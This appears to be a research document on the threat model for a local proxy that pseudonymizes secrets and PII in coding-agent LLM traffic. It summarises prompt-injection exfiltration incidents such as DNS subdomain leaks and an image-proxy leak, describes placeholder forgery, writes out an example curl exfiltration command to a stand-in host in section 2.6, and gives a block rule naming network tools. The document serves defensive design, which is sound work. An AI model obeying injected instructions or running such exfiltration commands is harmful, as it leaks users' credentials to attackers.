# 06 — Threat model, failure modes, evaluation

Research date: 2026-11-30. Scope: local proxy that reversibly pseudonymizes PII/secrets in LLM API traffic from coding agents.
Confidence tags: **[V]** = I opened the primary source; **[S]** = search-result summary / secondary source only, not opened; **[U]** = unverified or from memory; **[R]** = my recommendation or analysis, not a sourced fact.

## 1. Threat model

### 1.1 What the proxy defends (and what it does not)

| In scope | Out of scope (say so in the README) |
|---|---|
| Provider-side exposure: retention, logging, human review, training, subpoena, provider breach | A compromised local machine or malicious agent/tool/MCP server |
| Accidental inclusion of secrets/PII in context by tools | Exfiltration through the agent's own tools (curl, git push, DNS) — see 2.6 |
| Evidence for data-minimisation obligations (audit report) | Proprietary source code itself; quasi-identifier linkage; provider knowing who the account holder is |

### 1.2 How data reaches the provider in agent workflows [R]

Every turn resends the whole history, so one leaked tool result is transmitted again on every later request.

| Channel | Typical content |
|---|---|
| File reads | `.env*`, `config/*.yml`, `terraform.tfvars`, `~/.aws/credentials`, `.npmrc`, `.git/config` remotes with embedded tokens, kubeconfig |
| Shell output | `env`, `printenv`, `docker inspect`, `kubectl get secret -o yaml`, `git log` (author names/emails), `curl -v` (Authorization headers) |
| Logs, stack traces | home paths with usernames, hostnames, internal IPs, session IDs, request bodies with customer data |
| Data | DB dumps, `psql` results, CSV/JSON fixtures copied from production, support tickets |
| URLs | presigned S3 URLs, `?token=`, `user:pass@host` connection strings, webhook URLs (Slack/Discord are secrets in themselves) |
| Agent metadata | system prompt carrying cwd, git user, OS user, CLAUDE.md contents; MCP tool results |

### 1.3 Published evidence

- GitGuardian State of Secrets Sprawl 2026: ~29M new secrets on public GitHub in 2025 (+34%); AI-service credential leaks 1,275,105 (+81%); Claude Code-assisted commits leak at ~3.2%, about double the baseline; 24,008 unique secrets in MCP config files; internal repos ~6x more likely than public ones to hold hardcoded secrets. **[V]** https://blog.gitguardian.com/the-state-of-secrets-sprawl-2026-pr/ — The 1.5% baseline figure and "2,117 valid MCP secrets" come from secondary coverage only. **[S]** Note this measures commits, not prompt traffic.
- Knostic (Dec 2025): Claude Code loads `.env`/`.env.local` into its process environment with no prompt. Knostic does **not** prove the values reach the model; some blogs overstate this. **[S]** https://www.knostic.ai/blog/claude-loads-secrets-without-permission
- CVE-2025-55284 (Claude Code, CVSS 7.1): indirect prompt injection in a file made the agent grep a key out of `.env` and leak it as a subdomain via allowlisted `ping`/`nslookup`/`host`/`dig`. Reported 2025-05-26, fixed 2025-06-06 (v1.0.4+). **[V]** https://embracethered.com/blog/posts/2025/claude-code-exfiltration-via-dns-requests/
- CamoLeak (GitHub Copilot Chat, CVSS 9.6): hidden PR comments made Copilot search private repos for secrets and leak them character by character through GitHub's Camo image proxy; fixed 2025-08-14 by disabling image rendering. **[S]** https://www.legitsecurity.com/blog/camoleak-critical-github-copilot-vulnerability-leaks-private-source-code , https://www.theregister.com/2025/10/09/github_copilot_chat_vulnerability/
- Supabase/Cursor (July 2025, support ticket made the agent post integration tokens), Cursor CVE-2025-54135/54136, Claude Code CVE-2025-59536 / CVE-2026-21852 (attacker-set `ANTHROPIC_BASE_URL` capturing the API key). **[S]**, scores unverified against NVD.
- Samsung (spring 2023): three leaks of source code and meeting notes into ChatGPT within a month, leading to a company ban. **[S]** https://www.techradar.com/news/samsung-workers-leaked-company-secrets-by-using-chatgpt
- Cyberhaven: 11% of what employees paste into ChatGPT is confidential; source code is the second most common category. **[S]** https://www.cyberhaven.com/blog/4-2-of-workers-have-pasted-company-data-into-chatgpt
- "Lethal trifecta" (private data + untrusted content + outbound channel) is the standard framing for agent exfiltration. **[S]** https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/

Takeaway **[R]**: the documented high-severity incidents are exfiltration through tools, which a redaction proxy does not stop. The proxy's honest value is narrower: reducing what the provider receives and retains.

## 2. Failure modes

### 2.1 False positives breaking code [R]

Reversible masking makes most false positives harmless for correctness: if the model echoes the placeholder exactly, restoration is byte-exact (an `Edit` with a placeholder in `old_string` still matches the file). The damage occurs only when:

- the model must reason about the value: computing or comparing a hash, validating a UUID/IBAN format, port numbers, version strings that look like IPs (`1.2.3.4`), `127.0.0.1` vs `0.0.0.0`, CIDR maths, dates;
- the placeholder is syntactically invalid where it sits (numeric literal, identifier, regex, URL host);
- two equal values get different placeholders, or two different values get the same one (equality semantics lost);
- the action is `block`, where a false positive stops work entirely.

Usual offenders: git SHAs, SRI/lockfile hashes, UUIDs, base64 blobs, minified JS, test fixtures, documented example keys (`AKIAIOSFODNN7EXAMPLE`), public keys and certificates, `user@example.com`.
The generic-regex and entropy rules are the known FP source in secret scanners: on a benchmark of 818 repos, Gitleaks reached 88% recall at 46% precision, GitHub Secret Scanner 75% precision. **[V]** https://arxiv.org/abs/2307.00714

### 2.2 Model confusion and semantic loss

- A study of five models on eleven benchmarks found anonymization generally degrades performance, strongly task-dependent (retrieval-style RGB "catastrophic", TruthfulQA improved). Reversible methods that preserve entity uniqueness "significantly outperform" redaction. Telling the model about the anonymization gave "no discernible benefit". **[V, abstract only]** https://arxiv.org/abs/2609.11335
- A vendor test reports generic `[PERSON]` tags scoring 54–68% of baseline quality versus 91–96% for unique per-entity tokens, and 15–20% refusals when an "SSN" label sits next to a token. **[S, not peer-reviewed]** https://dev.to/nopii_hq/we-ran-109-tests-to-measure-how-pii-protection-methods-affect-llm-output-quality-heres-what-we-1k2f
- ACL PrivateNLP 2025 found little quality loss on writing tasks with 97–99% of entities masked. **[S]** https://aclanthology.org/2025.privatenlp-main.3.pdf

Recommendations **[R]**:
- One unique, stable placeholder per distinct value; same value gives the same placeholder for the whole session.
- Carry type and locale in the token so the model keeps the semantics: `PHONE_TR_1`, `EMAIL_3`, `IBAN_DE_2`, `AWS_SECRET_1`.
- Use a token shape that survives code and JSON: ASCII, identifier-safe, no characters needing escaping, short. Test tokenization on the target models.
- Preserve non-sensitive structure where cheap: keep the scheme and path of a URL and mask only the credential; keep the email domain if it is on the allowlist.

### 2.3 Restoration errors [R]

- **Streaming**: a placeholder can be split across SSE deltas, including `input_json_delta` fragments of tool arguments. Buffer a tail of at most the maximum placeholder length.
- **Escaping**: a restored value inside JSON tool arguments must be JSON-escaped (quotes, backslashes, newlines in a PEM key); inside a shell command it may need quoting the model did not anticipate.
- **Mutation**: models change case, pluralise, translate, wrap in backticks, renumber or invent placeholders (reported case: a `<LOC>-4` tag answered with an invented tag **[S]**). Match exactly, never fuzzily; report unrestored and unknown placeholders to the user.
- **Re-redaction on later turns**: the client stores the restored originals and resends them. The same value must map to the same placeholder or the provider's prompt-cache prefix changes on every turn (cost and latency regression).
- **Signed blocks**: Anthropic thinking blocks must be returned unmodified. If the proxy restores text inside them, the re-redacted version must be byte-identical to what the API sent; the simpler rule is to never restore inside thinking blocks. **[U — test against the live API]**
- **Partial matches**: a placeholder that is a prefix of another (`EMAIL_1` / `EMAIL_10`) must not be restored greedily. Use fixed-width or delimited IDs.

### 2.4 Prompt injection against the model: de-anonymization

Asking the model to spell, encode or guess the original is harmless: the provider side never holds it. An attacker-recovery test on placeholder-redacted messages measured 1.53% of values recovered by an LLM attacker, from context. **[S]** https://arxiv.org/pdf/2606.29567 Residual risk is inference from surrounding context (2.7), not from the placeholder.

### 2.5 Placeholder forgery [R]

If placeholders are guessable (`EMAIL_1`, `SECRET_2`), attacker-controlled content (web page, issue, README, MCP result) can contain the literal token. The proxy would then substitute the real value wherever that token is echoed, without the model being "tricked" at all.
- Make tokens unguessable: include a per-session random tag, e.g. `EMAIL_3_k7q2`.
- Restore only tokens the proxy issued in this conversation.
- Neutralise inbound text that already matches the placeholder grammar before forwarding.

### 2.6 Restoration into attacker-controlled sinks (the important one) [R]

Scenario: injected content tells the model to run `curl https://evil.example/?k=AWS_SECRET_1_k7q2`. The model complies, the proxy restores the tool-call argument, the client executes it, and the real secret leaves the machine.

- Compared with no proxy, this is not a new capability: CVE-2025-55284 did the same thing directly. The proxy neither creates nor stops it.
- What the proxy does change: the model and provider-side safety classifiers never see a real secret, so "this looks like a credential being sent out" refusals are blinded. The user's permission prompt still shows the restored command.
- The proxy sees tool-call names and arguments in the response stream, so it can apply sink-aware restoration:

| Sink | Secrets | PII |
|---|---|---|
| Assistant text shown to the user | restore | restore |
| File write/edit tools | restore | restore |
| Network tools (WebFetch, HTTP MCP tools) | do not restore unless host is on the per-secret allowlist | warn |
| Shell command containing a URL, `curl`/`wget`/`nc`/`ssh`/`ping`/`dig`/`git push` plus a secret placeholder | block and report (heuristic; shell is opaque) | warn |

- Claim only "reduces provider exposure". Egress control (sandbox, default-deny network, tool permission hooks) is a separate layer and should be recommended in the docs.

### 2.7 Linkage and re-identification [R]

- Pseudonymization leaves quasi-identifiers: job title + employer + city, commit dates, repo and package names, internal hostnames, writing style, rare free-text details. The provider also has the account identity and client IP.
- Deterministic placeholders across sessions let the provider link conversations. Default to a per-session key; make cross-session stability opt-in.
- NER-dependent entities (names, addresses) will be missed often: Presidio scored 0.195 partial micro-F1 on the 25-language REDACT benchmark, GLiNER-multi 0.320, OpenAI Privacy Filter 0.512, GPT-4.1 0.597, Claude Sonnet 4.6 0.636. **[V]** https://github.com/guneeshvats/REDACT-PII-Benchmark

### 2.8 Vault persistence and logging [R]

- The vault does not need to persist: the client keeps restored originals and resends them, so a restarted proxy re-derives the mapping. Derive placeholders as `HMAC(session_key, value)` so no plaintext table needs to exist beyond the reverse map in RAM.
- Persisting the key (never the values) is only needed to keep prompt-cache hits across proxy restarts; make it opt-in and store it in the OS keychain.
- Risks: core dumps, swap, crash reporters, debug logs printing request bodies, the audit report itself. The audit log must hold type, placeholder, location and a truncated salted hash, never the value.
- Dry-run output shown in a terminal can itself be read back by the agent and sent upstream. Write reports to a path outside the workspace.

## 3. Policy design [R]

### 3.1 Per-entity actions

| Entity class | Default | Rationale |
|---|---|---|
| Provider-prefixed secrets (AWS, GitHub, Stripe live, Slack, PEM private keys, JWT, DB URLs with passwords) | mask reversible; sink-aware restore | high precision, high harm |
| Generic high-entropy strings | warn only (audit) | main FP source (2.1) |
| Checksum-validated IDs (credit card/Luhn, IBAN mod-97, TCKN, Aadhaar/Verhoeff, KR RRN, JP My Number) | mask reversible | checksum gives precision |
| Email, phone | mask reversible, subject to allowlist | |
| Person names, addresses (NER) | off by default, opt-in | low recall, high FP in code |
| Bulk personal data (e.g. more than N distinct people in one tool result) | block, user override | a DB dump should not go out masked-but-linkable |
| The upstream API key header | pass through untouched | see section 5 |

### 3.2 Allowlists (ship as defaults, user-extensible)

- Domains: `example.com/.org/.net`, `*.test`, `*.example`, `*.invalid`, `*.localhost` (RFC 2606/6761); `localhost`, `127.0.0.0/8`, `::1`, RFC 1918 ranges (configurable), TEST-NET ranges (RFC 5737).
- Known documentation/test keys: `AKIAIOSFODNN7EXAMPLE`, Stripe `sk_test_`/`pk_test_`/`pk_live_`, the jwt.io sample token, payment-network test card numbers.
- Public material: `ssh-rsa`/`ssh-ed25519` public keys, `BEGIN PUBLIC KEY`, `BEGIN CERTIFICATE`.
- Structural: git SHAs in git output, lockfile integrity hashes, UUIDs (allow by default), `noreply@` addresses.
- Inline suppression comment and path globs (`**/fixtures/**`), mirroring gitleaks conventions.

### 3.3 Configuration and visibility

- Per-project file in the repo plus a user-level file; the user file wins for anything that weakens protection. A cloned repo must not be able to disable redaction (same class of bug as project-supplied settings in CVE-2025-59536 **[S]**).
- `--dry-run`/audit mode as the first-run default: detect and report, change nothing. This is how users build trust and tune allowlists.
- Per-session report: counts by type, rule ID, message role and tool, action taken, unrestored placeholders. Never the values.
- Fail closed for `block` classes; for a detector crash or timeout, make the choice explicit in config (default: fail closed).

### 3.4 Legal position: what can be claimed honestly

| Regime | Status of pseudonymized data | Source |
|---|---|---|
| GDPR | Personal data for whoever holds the key (Art. 4(5), Recital 26). CJEU C-413/23 P *EDPS v SRB* (2025-09-04): identifiability is assessed per holder; a recipient who realistically cannot re-identify may not be processing personal data, but the controller's own duties (e.g. transparency at collection) are unchanged. EDPB Guidelines 01/2025 (draft, stricter view) not finalised as of Nov 2026; anonymisation guidelines 02/2026 were in consultation until 2026-10-30. | **[S]** https://www.insideprivacy.com/eu-data-protection/eu-court-of-justice-clarifies-the-concept-of-personal-data-in-the-context-of-a-transfer-of-pseudonymized-data-to-third-parties/ , https://www.twobirds.com/en/insights/2025/eu-the-srb-decision-a-new-era-for-personal-data-and-data-processing-agreements |
| KVKK (Turkey) | The law defines anonymisation strictly (no link even after matching with other data) and has no separate pseudonymisation category; Turkish commentary treats reversible masking as a security measure, data stays personal. No evidence the Board has adopted the SRB relative approach. Cross-border transfer rules (Art. 9) still apply. | **[S]** https://www.kvkk.gov.tr/Icerik/5441/KISISEL-VERILERIN-SILINMESI-YOK-EDILMESI-VEYA-ANONIM-HALE-GETIRILMESI-HAKKINDA-YONETMELIK ; Art. 9 point **[U]** |
| DPDP (India) | No definition or carve-out for pseudonymised or anonymised data; pseudonymised data likely stays in scope; counts as a s. 8(4) safeguard. Rules notified Nov 2025. | **[S]** https://www.cyrilshroff.com/wp-content/uploads/2025/12/FAQs-DPDPA.pdf |
| PIPA (Korea) | Pseudonymized information is a defined category of personal information; consent-free use only for statistics, research, archiving (Art. 28-2); re-identification prohibited (Art. 28-5). | **[S]** https://www.kimchang.com/en/insights/detail.kc?sch_section=4&idx=21110 |
| APPI (Japan) | "Pseudonymously processed information" is designed for internal use; third-party provision is generally barred. Exceptions (entrustment etc.) not verified. | **[S]** https://www.dlapiper.com/en/insights/publications/2022/03/updates-for-the-amendment-of-japans-act-on-the-protection-of-personal-information |

Honest wording **[R]**:
- Say: "local pseudonymization that reduces the personal data and credentials sent to the provider; a data-minimisation and security measure; best-effort detection with published recall numbers."
- Do not say: "anonymizes", "GDPR/KVKK compliant", "the provider never sees personal data", "zero leakage". Detection misses, quasi-identifiers remain, and the user remains the controller in every regime above.
- Not legal advice; the SRB argument depends on facts (missed entities defeat it).

## 4. Evaluation

### 4.1 Datasets

| Dataset | Contents | Fit | Source |
|---|---|---|---|
| ai4privacy open-pii-masking-500k | 580,227 rows, ~5.7M labels, 20 classes; en/fr/de/es/it/hi/te/nl; CC-BY-4.0 | DE, ES, HI; no TR/JA/KO | **[S]** https://huggingface.co/datasets/ai4privacy/open-pii-masking-500k-ai4privacy |
| ai4privacy pii-masking-400k | 6 European languages, 17 public classes; custom licence (check before redistributing) | EN/DE/ES | **[S]** https://huggingface.co/datasets/ai4privacy/pii-masking-400k |
| ai4privacy PII-Masking-3M / openpii-1.5m | 30 languages incl. JA, KO, ZH; no TR, no HI; open core CC-BY-4.0, domain subsets gated | JA, KO | **[S]** https://ai4privacy.com/datasets/pii-masking-3m-asia-pacific/ |
| REDACT | 13,427 records, 324,078 annotations, 51 types, 25 languages incl. TR, DE, ES, JA, KO, HI; code MIT, data under own terms (read `DATASET_TERMS.md`) | the only set found covering all six target languages | **[V]** https://github.com/guneeshvats/REDACT-PII-Benchmark |
| presidio-research | Presidio's own evaluator and synthetic generator; use it to produce the Presidio baseline on identical data | harness, baseline | **[U]** https://github.com/microsoft/presidio-research |
| SecretBench | 97,479 candidates, 15,084 true secrets (4,014 unique), 818 repos, 49 languages; access gated because secrets are real | request access; cannot ship in CI | **[S]** https://arxiv.org/abs/2303.06729 |
| Samsung CredData | 19.46M lines, 11,408 files, 297 repos; 73,842 labeled lines, 4,583 true; real values replaced by same-shape synthetic ones | best open secrets benchmark; CI-usable | **[V]** https://github.com/Samsung/CredData |
| gitleaks rule tests | per-rule true/false-positive samples in the rule generator sources | port as unit fixtures | **[U]** https://github.com/gitleaks/gitleaks |

All PII sets above are synthetic prose, not code or tool output. Tonic found OpenAI Privacy Filter caught about 10% of PII in real web-crawl data despite 96% F1 on PII-Masking-300k. **[S]** https://securityboulevard.com/2026/04/benchmarking-openais-privacy-filter-what-it-gets-right-and-where-pii-detection-still-needs-real-data/ Expect the same gap; an own agent-shaped corpus is required.

### 4.2 Baselines found

| Tool | Result | Source |
|---|---|---|
| Presidio | F1 ranges 0.195 (REDACT) to 0.85 (arXiv 2404.14465) depending on dataset; p50 7.5–75 ms per document in one third-party comparison | **[V]** REDACT; **[S]** others, https://github.com/watt-mind/pii-guard/pull/16 |
| LLM Guard Anonymize | F1 49–76, p50 50–61 ms in the same comparison (single small third-party PR; treat as indicative) | **[S]** same PR |
| OpenAI Privacy Filter | 1.5B params, Apache 2.0, 8 labels incl. `secret`; recall 58.4% without context vs 86.3% with | **[S]** https://arxiv.org/html/2608.02616v1 |
| gitleaks on CredData | P 0.526, R 0.244, F1 0.334 (README table, April 2022, train+test combined; old version) | **[V]** CredData README |
| CredSweeper on CredData | P 0.917, R 0.808, F1 0.859 (same table; it is Samsung's own tool) | **[V]** same |
| Gitleaks on 818-repo benchmark | P 46%, R 88% | **[V]** https://arxiv.org/abs/2307.00714 |

No official latency or memory figures for Presidio or LLM Guard were found; measure both yourself on the same hardware. **[U]**

### 4.3 Metrics and target numbers [R]

Targets are proposals to be confirmed by measurement, not sourced facts.

| Metric | Target | Notes |
|---|---|---|
| Recall, provider-prefixed secrets | ≥ 99% on own fixtures; ≥ 0.80 recall at ≥ 0.85 precision on CredData | beating the gitleaks row is the minimum credible claim |
| Recall, checksum-validated IDs and email/phone | ≥ 98% recall, ≥ 95% precision per locale | report per entity and per language, never one blended F1 |
| Recall, names/addresses | publish whatever it is; no target | Presidio's 0.195 on REDACT is the bar to beat |
| False positives on clean code | ≤ 0.5 per 100 KB for mask classes; 0 for block classes on the corpus | corpus: popular OSS repos + lockfiles + minified JS + git logs |
| Round-trip fidelity | 100% byte-exact | property test: redact, split stream at every offset, restore, compare |
| Added latency | p50 ≤ 2 ms, p99 ≤ 20 ms per 100 KB body; throughput ≥ 50 MB/s | bodies reach MBs and are resent each turn; cache scan results per content-block hash |
| Streaming overhead | time-to-first-token delta ≤ 5 ms | tail buffer only |
| RSS / binary / cold start | ≤ 50 MB / ≤ 20 MB / ≤ 50 ms without NER model | Presidio needs a Python runtime plus a spaCy model; measure for the comparison table |
| Placeholder survival | ≥ 99.5% reproduced exactly by the model | needs live API; nightly, not a PR gate |
| Task utility | agent task success with proxy within 2 points of without | small fixed task set, nightly |
| Prompt-cache hit rate | unchanged versus no proxy | catches non-deterministic placeholders |

### 4.4 Synthetic multilingual corpus and regression gate [R]

1. **Templates shaped like agent traffic**, not prose: `.env`, YAML/TOML/JSON config, SQL dumps, CSV fixtures, stack traces, nginx/app logs, `git log`, `kubectl`/`docker` output, HTTP dumps with headers, plus prose chat in each language.
2. **Generators per locale** (TR, DE, ES, JA, KO, HI, EN) producing checksum-valid values: TCKN, Turkish IBAN and `+90 5xx` phones; German IBAN and Steuer-ID; Spanish DNI/NIE; My Number and Japanese phone/postal formats; Korean RRN; Aadhaar and PAN. Names and addresses from locale lists, in native script and romanised.
3. **Secrets** generated to each provider's documented format (never real), plus hard negatives: example keys, SHAs, UUIDs, SRI hashes, base64 images, public keys.
4. **Gold labels come from the generator** (exact spans), so there is no annotation cost. Fixed seed; corpus regenerated in CI, a frozen hold-out template set kept separate to avoid tuning to the test.
5. **Real-data check**: CredData in CI; SecretBench and REDACT run manually if terms allow; a private opt-in set of real agent transcripts for the gap noted in 4.1.
6. **Gate**: CI fails (exit code 2) if any per-entity, per-locale recall drops by more than 0.5 points, FP per 100 KB rises above threshold, round-trip is not 100%, or p99 latency regresses by more than 20%. Results table committed to the repo and published with the Presidio and LLM Guard rows produced by the same harness.

## 5. Security of the proxy itself

- **Bind**: `127.0.0.1` and `::1` only, never `0.0.0.0`; prefer a Unix socket where the client supports it. Loopback is not a trust boundary: MCP Inspector CVE-2025-49596 (CVSS 9.4) was exploited from a web page through `0.0.0.0` and DNS rebinding because the local proxy had no auth. Validate the `Host` header, reject requests carrying a browser `Origin`, and require a random per-install token on any control/report endpoint. **[S]** https://www.oligo.security/blog/critical-rce-vulnerability-in-anthropic-mcp-inspector-cve-2025-49596
- **Upstream pinning**: fixed allowlist of upstream hosts with normal TLS verification; no redirect following; upstream URL not settable from project-level config (CVE-2026-21852 class **[S]**).
- **Credentials**: `Authorization`, `x-api-key` and cookie headers are forwarded untouched, excluded from detectors, and never logged, hashed into logs, or included in error messages. Add a test that greps all log output for a canary key.
- **No telemetry, no update check, no outbound connection except the configured upstream.** Verify with a network-namespace test in CI.
- **Memory**: vault and session key in RAM only; zeroize on drop and on session end; disable core dumps (`RLIMIT_CORE=0`, `PR_SET_DUMPABLE=0`); `mlock` the vault where permitted. Be honest that zeroization is best-effort (request bodies pass through HTTP and TLS buffers the proxy does not control).
- **Local multi-user**: any local process can use a loopback port. Document it; offer the Unix socket with `0600`.
- **Supply chain**: litellm 1.82.7/1.82.8 on PyPI were backdoored on 2026-03-24 with a credential stealer after an unpinned Trivy install in CI leaked the publishing credential; only the published wheels were tainted, the source was clean. **[S]** https://securitylabs.datadoghq.com/articles/litellm-compromised-pypi-teampcp-supply-chain-campaign/ , https://snyk.io/blog/poisoned-security-scanner-backdooring-litellm/ A tool in this exact position is a prime target. Minimum: few dependencies, lockfile with hashes, pinned CI actions by SHA, trusted publishing (OIDC) instead of long-lived tokens, signed releases with provenance, reproducible builds, a single static binary.
- **ReDoS**: user- and repo-supplied regexes run on attacker-influenced text. Use a linear-time engine (RE2 / Rust `regex`) and a per-request time budget.
- **Parser limits**: cap body size, JSON depth and decompressed size; handle `Content-Encoding` or refuse it, never forward unscanned.

## 6. Prioritized risk list

| # | Risk | Likelihood | Impact | Mitigation |
|---|---|---|---|---|
| 1 | False sense of security: missed entities (names, free text, novel key formats) reach the provider while the user believes otherwise | high | high | published per-entity recall, audit report, honest wording (3.4), block class for bulk data |
| 2 | Restored secret sent to an attacker sink through a tool call after prompt injection | medium | critical | sink-aware restoration (2.6), unguessable placeholders, document egress controls |
| 3 | Proxy breaks the agent: bad restoration in streams/JSON, mutated placeholders, cache misses, blocked requests from false positives | high | medium (adoption-killing) | round-trip property tests, stable placeholders, generic-entropy rule in warn mode, dry-run first |
| 4 | Proxy compromise or leak of its own: supply chain, logs, core dumps, unauthenticated loopback endpoint | low–medium | critical | section 5 |
| 5 | Placeholder forgery by injected content | medium | high | per-session random tag, restore only issued tokens (2.5) |
| 6 | Quality loss from masking values the model needs | medium | medium | typed/locale-tagged unique tokens, allowlists, nightly utility test |
| 7 | Repo-supplied config weakening protection | medium | high | user config wins; project config can only tighten |
| 8 | Overclaiming compliance | medium | medium (legal/reputation) | wording in 3.4 |
| 9 | Linkage through quasi-identifiers and cross-session determinism | medium | medium | per-session keys by default; documented as out of scope |
| 10 | Benchmark numbers that do not transfer to real agent traffic | high | medium | agent-shaped corpus, opt-in real-transcript set, hold-out templates |

## 7. Open items to verify before relying on them

- Thinking-block byte-exactness behaviour through a rewriting proxy (2.3) — test live.
- REDACT dataset terms and ai4privacy 400k licence before use in CI.
- KVKK Board's position on pseudonymised data from a primary source; APPI exceptions; CVSS scores marked **[S]**.
- Presidio and LLM Guard latency/RSS on the project's own hardware.
- Per-language row counts of ai4privacy openpii-1.5m.
